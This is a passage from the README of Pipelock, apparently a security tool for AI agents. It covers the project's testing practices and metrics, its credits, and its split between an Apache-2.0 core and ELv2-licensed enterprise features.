Go unit and integration tests live alongside their packages (`*_test.go`) under `cmd/`, `internal/`, `enterprise/`, and `sdk/`, with package-local fixtures in `testdata/` subdirectories.

---

## Testing

Pipelock is tested like a security product. The open-source core has unit, integration, and end-to-end tests. A separate private adversarial suite exercises attack classes against the production binary. Every bypass graduates into a regression test before release.

| Metric | Value |
|--------|-------|
| Go tests (with `-race`) | Unit, integration, and end-to-end paths |
| Coverage gate (codecov) | 91% Apache-2.0 core project, 90% patch on new code |
| Evasion coverage | Public bypass-resistance matrix + private adversarial corpus |
| Scanner hot-path overhead | Historical scanner measurements and current receipt workload results: [docs/performance.md](docs/performance.md) |
| CI matrix | Go 1.26 + 1.27, CodeQL, golangci-lint |
| Supply chain | SLSA provenance, CycloneDX SBOM, cosign signatures |

Use the [pre-commit checklist](CONTRIBUTING.md#pre-commit-checklist) to verify locally. First-party benchmark evidence: the public [agent-egress-bench](https://github.com/pipelab-org/agent-egress-bench) corpus. See the [live results](https://pipelab.org/gauntlet/results/).

---

## Credits

- Architecture influenced by [Anthropic's Claude Code sandboxing](https://www.anthropic.com/engineering/claude-code-sandboxing) and [sandbox-runtime](https://github.com/anthropic-experimental/sandbox-runtime)
- Threat model informed by [OWASP Agentic AI Top 10](https://genai.owasp.org/resource/owasp-top-10-for-agentic-applications-for-2026/)
- See [docs/comparison.md](docs/comparison.md) for how Pipelock relates to other tools in this space
- Security review contributions from Dylan Corrales

See the [contributor guide](CONTRIBUTING.md) for development and review, and the [project charter](CHARTER.md) for the license promise and how to propose changes to public contracts.

If Pipelock is useful, please [star this repository](https://github.com/pipelab-org/pipelock). It helps others find the project.

---

## License

Pipelock core is licensed under the **Apache License 2.0**. Copyright 2026 Joshua Waldrep.

Multi-agent features (per-agent identity, budgets, and configuration isolation)
are in the `enterprise/` directory, gated by the `enterprise` build tag and licensed
under the **Elastic License 2.0 (ELv2)**. These features activate with a valid license key.

The open-source core works independently without paid features. All scanning, detection,
and single-agent protection is free.

Pre-built release artifacts (Homebrew, GitHub releases, Docker images) include paid-tier
code that activates with a valid license key. Building from source with `make build`, `make install`, or the
repository `Dockerfile` produces a Community-only binary.

See [LICENSE](LICENSE) for the Apache 2.0 text and [enterprise/LICENSE](enterprise/LICENSE) for the ELv2 text.
